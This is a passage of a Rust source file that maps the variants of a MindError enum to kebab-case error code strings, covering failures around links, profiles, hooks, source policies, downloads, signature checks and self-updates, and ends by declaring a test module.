            MindError::BadDuration { .. } => "bad-duration",
            MindError::SettingsJson { .. } => "settings-json",
            MindError::NoMatchingRelease { .. } => "no-matching-release",
            MindError::InvalidRoot { .. } => "invalid-root",
            MindError::LinkNotASkill { .. } => "link-not-a-skill",
            MindError::BadKindFlag { .. } => "bad-kind-flag",
            MindError::LinkNotAFile { .. } => "link-not-a-file",
            MindError::LinkKindNotSupported { .. } => "link-kind-not-supported",
            MindError::LinkNotLinkableFile { .. } => "link-not-linkable-file",
            MindError::LinkKindUnresolved { .. } => "link-kind-unresolved",
            MindError::LinkKindMismatch { .. } => "link-kind-mismatch",
            MindError::LinkRefUnsatisfiable { .. } => "link-ref-unsatisfiable",
            MindError::BadIgnorePattern { .. } => "bad-ignore-pattern",
            MindError::IgnoresOwnAnchor { .. } => "ignores-own-anchor",
            MindError::ExpandsIgnoredFile { .. } => "expands-ignored-file",
            MindError::InvalidLearnPattern { .. } => "invalid-learn-pattern",
            MindError::LearnPatternNoMatch { .. } => "learn-pattern-no-match",
            MindError::InvalidProfileName { .. } => "invalid-profile-name",
            MindError::ProfileNotFound { .. } => "profile-not-found",
            MindError::ProfileFlagOnItemLink { .. } => "profile-flag-on-item-link",
            MindError::DuplicateItem { .. } => "duplicate-item",
            MindError::ReviewFailed { .. } => "review-failed",
            MindError::SourceNotAllowed { .. } => "source-not-allowed",
            MindError::LocalMeldForbidden { .. } => "local-meld-forbidden",
            MindError::InsecureTransportForbidden { .. } => "insecure-transport-forbidden",
            MindError::UnpinnedSourceForbidden { .. } => "unpinned-source-forbidden",
            MindError::InvalidPolicy { .. } => "invalid-policy",
            MindError::LobesLocked { .. } => "lobes-locked",
            MindError::HookFailed { .. } => "hook-failed",
            MindError::UnsupportedPlatform { .. } => "unsupported-platform",
            MindError::DownloadFailed { .. } => "download-failed",
            MindError::SelfUpdateRefused { .. } => "self-update-refused",
            MindError::ReleaseAssetEmpty => "release-asset-empty",
            MindError::TargetNotWritable { .. } => "target-not-writable",
            MindError::NotADirectory { .. } => "not-a-directory",
            MindError::ConfirmationRequired { .. } => "confirmation-required",
            MindError::DestinationNotRepo { .. } => "destination-not-repo",
            MindError::NestedInHook => "nested-in-hook",
            MindError::InvalidRef { .. } => "invalid-ref",
            MindError::AbsorbCollision { .. } => "absorb-collision",
            MindError::AgentCollision { .. } => "agent-collision",
            MindError::SkillCollision { .. } => "skill-collision",
            MindError::UnsafeName { .. } => "unsafe-name",
            MindError::DigestMismatch { .. } => "digest-mismatch",
            MindError::SignatureVerificationFailed { .. } => "signature-verification-failed",
            MindError::SelfUpdatePolicy { .. } => "self-update-policy",
            MindError::HomebrewManaged { .. } => "homebrew-managed",
            MindError::SelfUpdateInvalidTarget { .. } => "self-update-invalid-target",
            MindError::StateTooNew { .. } => "state-too-new",
            MindError::ManifestJournal { .. } => "manifest-journal",
            MindError::RecoveryPending { .. } => "recovery-pending",
            MindError::TransactionJournal { .. } => "transaction-journal",
            MindError::BuildEventRequiresItemTarget => "build-event-requires-item-target",
            MindError::ItemsEventRequiresSourceTarget => "items-event-requires-source-target",
            MindError::HookAborted { .. } => "hook-aborted",
            MindError::HookInterrupted { .. } => "hook-interrupted",
            MindError::BadHistorySince { .. } => "bad-history-since",
            MindError::LobeBaseMissing { .. } => "lobe-base-missing",
            MindError::UnsafeClonePath { .. } => "unsafe-clone-path",
            MindError::AmbiguousHookTarget { .. } => "ambiguous-hook-target",
            MindError::LinkedSourceGone { .. } => "linked-source-gone",
            MindError::HooksNotRun { .. } => "hooks-not-run",
        }
    }
}

#[cfg(test)]
mod tests;
